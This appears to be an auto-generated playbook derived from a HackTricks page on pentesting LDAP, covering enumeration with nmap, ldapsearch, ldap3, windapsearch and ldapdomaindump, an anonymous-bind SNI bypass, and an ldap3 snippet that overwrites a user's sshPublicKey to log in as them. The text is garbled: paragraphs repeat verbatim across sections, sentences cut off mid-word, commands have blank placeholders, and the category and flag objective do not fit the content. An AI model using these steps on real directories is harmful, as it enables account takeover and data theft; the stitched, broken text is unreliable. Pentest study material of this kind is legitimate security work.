# 389, 636, 3268, 3269 - Pentesting LDAP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-672A4527C55C52BE`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-ldap.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-ldap.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: osint

**Category:** `osint`
**Subcategory:** `username_investigation`
**Platform:** Unknown
**Difficulty:** 

## Description

LDIF (LDAP Data Interchange Format) defines the directory content as a set of records. It can also represent update requests (Add, Modify, Delete, Rename). Lines 1-3 define the top level domain local Lines 5-8 define the first level domain moneycorp (moneycorp.local) Lines 10-16 define 2 organizational units: dev and sales Lines 18-26 create an object of the domain and assign attributes with values

## Concept

LDIF (LDAP Data Interchange Format) defines the directory content as a set of records. It can also represent update requests (Add, Modify, Delete, Rename). Lines 1-3 define the top level domain local Lines 5-8 define the first level domain moneycorp (moneycorp.local) Lines 10-16 define 2 organizational units: dev and sales Lines 18-26 create an object of the domain and assign attributes with values

## Objective

Reproduce the documented solution for 389, 636, 3268, 3269 - Pentesting LDAP and recover the flag.

## Prerequisites

- Install: pip3 install ldapdomaindump

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- LDAP Data Interchange Format
- Write data
- Bypass TLS SNI check
- Valid Credentials

## Tools

nmap, python, file, john, hydra

## Phases

### analysis: LDAP Data Interchange Format

LDIF (LDAP Data Interchange Format) defines the directory content as a set of records. It can also represent update requests (Add, Modify, Delete, Rename). Lines 1-3 define the top level domain local Lines 5-8 define the first level domain moneycorp (moneycorp.local) Lines 10-16 define 2 organizational units: dev and sales Lines 18-26 create an object of the domain and assign attributes with values

```bash
dn: dc=local
dc: local
objectClass: dcObject

dn: dc=moneycorp,dc=local
dc: moneycorp
objectClass: dcObject
objectClass: organization

dn ou=it,dc=moneycorp,dc=local
objectClass: organizationalUnit
ou: dev

dn: ou=marketing,dc=moneycorp,dc=local
objectClass: organizationalUnit
Ou: sales

dn: cn= ,ou= ,dc=moneycorp,dc=local
objectClass: personalData
cn:
sn:
gn:
uid:
ou:
mail: pepe@hacktricks.xyz
phone: 23627387495
```

### analysis: Write data

Note that if you can modify values you could be able to perform really interesting actions. For example, imagine that you can change the "sshPublicKey" information of your user or any user. It's highly probable that if this attribute exist, then ssh is reading the public keys from LDAP. If you can modify the public key of a user you will be able to login as that user even if password authentication is not enabled in ssh.

```bash
# Example from https://www.n00py.io/2020/02/exploiting-ldap-server-null-bind/
>>> import ldap3
>>> server = ldap3.Server('x.x.x.x', port =636, use_ssl = True)
>>> connection = ldap3.Connection(server, 'uid=USER,ou=USERS,dc=DOMAIN,dc=DOMAIN', 'PASSWORD', auto_bind=True)
>>> connection.bind()
True
>>> connection.extend.standard.who_am_i()
u'dn:uid=USER,ou=USERS,dc=DOMAIN,dc=DOMAIN'
>>> connection.modify('uid=USER,ou=USERS,dc=DOMAINM=,dc=DOMAIN',{'sshPublicKey': [(ldap3.MODIFY_REPLACE, ['ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDHRMu2et/B5bUyHkSANn2um9/qtmgUTEYmV9cyK1buvrS+K2gEKiZF5pQGjXrT71aNi5VxQS7f+s3uCPzwUzlI2rJWFncueM1AJYaC00senG61PoOjpqlz/EUYUfj6EUVkkfGB3AUL8z9zd2Nnv1kKDBsVz91o/P2GQGaBX9PwlSTiR8OGLHkp2Gqq468QiYZ5txrHf/l356r3dy/oNgZs7OWMTx2Rr5ARoeW5fwgleGPy6CqDN8qxIWntqiL1Oo4ulbts8OxIU9cVsqDsJzPMVPlRgDQesnpdt4cErnZ+Ut5ArMjYXR2igRHLK7atZH/qE717oXoiII3UIvFln2Ivvd8BRCvgpo+98PwN8wwxqV7AWo0hrE6dqRI7NC4yYRMvf7H8MuZQD5yPh2cZIEwhpk7NaHW0YAmR/WpRl4LbT+o884MpvFxIdkN1y1z+35haavzF/TnQ5N898RcKwll7mrvkbnGrknn+IT/v3US19fPJWzl1/pTqmAnkPThJW/k= badguy@evil'])]})
```

### exploitation: Bypass TLS SNI check

According to this writeup just by accessing the LDAP server with an arbitrary domain name (like company.com) he was able to contact the LDAP service and extract information as an anonymous user:

```bash
ldapsearch -H ldaps://company.com:636/ -x -s base -b '' "(objectClass=*)" "*" +
```

### analysis: Valid Credentials

If you have valid credentials to login into the LDAP server, you can dump all the information about the Domain Admin using: ldapdomaindump

```bash
pip3 install ldapdomaindump
ldapdomaindump  [-r ] -u '\' -p '' [--authtype SIMPLE] --no-json --no-grep [-o /path/dir]
```

### analysis: Automated

Using this you will be able to see the public information (like the domain name):

```bash
nmap -n -sV --script "ldap* and not brute"  #Using anonymous credentials
```

### analysis: Python

See LDAP enumeration with python You can try to enumerate a LDAP with or without credentials using python: pip3 install ldap3 First try to connect without credentials: If the response is True like in the previous example, you can obtain some interesting data of the LDAP (like the naming context or domain name) server from: Once you have the naming context you can make some more exciting queries. This simply query should show you all the objects in the directory: Or dump the whole ldap:

```bash
>>> import ldap3
>>> server = ldap3.Server('x.X.x.X', get_info = ldap3.ALL, port =636, use_ssl = True)
>>> connection = ldap3.Connection(server)
>>> connection.bind()
True
>>> server.info
```

### analysis: Python (command 2)

See LDAP enumeration with python You can try to enumerate a LDAP with or without credentials using python: pip3 install ldap3 First try to connect without credentials: If the response is True like in the previous example, you can obtain some interesting data of the LDAP (like the naming context or domain name) server from: Once you have the naming context you can make some more exciting queries. This simply query should show you all the objects in the directory: Or dump the whole ldap:

```bash
>>> server.info
DSA info (from DSE):
Supported LDAP versions: 3
Naming contexts:
dc=DOMAIN,dc=DOMAIN
```

### analysis: Python (command 3)

See LDAP enumeration with python You can try to enumerate a LDAP with or without credentials using python: pip3 install ldap3 First try to connect without credentials: If the response is True like in the previous example, you can obtain some interesting data of the LDAP (like the naming context or domain name) server from: Once you have the naming context you can make some more exciting queries. This simply query should show you all the objects in the directory: Or dump the whole ldap:

```bash
>>> connection.search(search_base='DC=DOMAIN,DC=DOMAIN', search_filter='(&(objectClass=*))', search_scope='SUBTREE', attributes='*')
True
>> connection.entries
```

### analysis: windapsearch

Windapsearch is a Python script useful to enumerate users, groups, and computers from a Windows domain by utilizing LDAP queries.

```bash
# Get computers
python3 windapsearch.py --dc-ip {target_ip} -u john@domain.local -p password --computers
# Get groups
python3 windapsearch.py --dc-ip {target_ip} -u john@domain.local -p password --groups
# Get users
python3 windapsearch.py --dc-ip {target_ip} -u john@domain.local -p password --da
# Get Domain Admins
python3 windapsearch.py --dc-ip {target_ip} -u john@domain.local -p password --da
# Get Privileged Users
python3 windapsearch.py --dc-ip {target_ip} -u john@domain.local -p password --privileged-users
```

### analysis: ldapsearch

Check null credentials or if your credentials are valid: If you find something saying that the "_bind must be completed_" means that the credentials are incorrect. You can extract everything from a domain using: Extract users: Extract computers: Extract my info: Extract Domain Admins: Extract Domain Users: Extract Enterprise Admins: Extract Administrators: Extract Remote Desktop Group: To see if you have access to any password you can use grep after executing one of the queries: Please, notice t

```bash
ldapsearch -x -H ldap:// -D '' -w '' -b "DC=,DC="
ldapsearch -x -H ldap:// -D '\' -w '' -b "DC=,DC="
```

### analysis: ldapsearch (command 2)

Check null credentials or if your credentials are valid: If you find something saying that the "_bind must be completed_" means that the credentials are incorrect. You can extract everything from a domain using: Extract users: Extract computers: Extract my info: Extract Domain Admins: Extract Domain Users: Extract Enterprise Admins: Extract Administrators: Extract Remote Desktop Group: To see if you have access to any password you can use grep after executing one of the queries: Please, notice t

```bash
# CREDENTIALS NOT VALID RESPONSE
search: 2
result: 1 Operations error
text: 000004DC: LdapErr: DSID-0C090A4C, comment: In order to perform this opera
 tion a successful bind must be completed on the connection., data 0, v3839
```

### analysis: ldapsearch (command 3)

Check null credentials or if your credentials are valid: If you find something saying that the "_bind must be completed_" means that the credentials are incorrect. You can extract everything from a domain using: Extract users: Extract computers: Extract my info: Extract Domain Admins: Extract Domain Users: Extract Enterprise Admins: Extract Administrators: Extract Remote Desktop Group: To see if you have access to any password you can use grep after executing one of the queries: Please, notice t

```bash
ldapsearch -x -H ldap:// -D '\' -w '' -b "DC=,DC="
-x Simple Authentication
-H LDAP Server
-D My User
-w My password
-b Base site, all data from here will be given
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-ldap.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-ldap.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
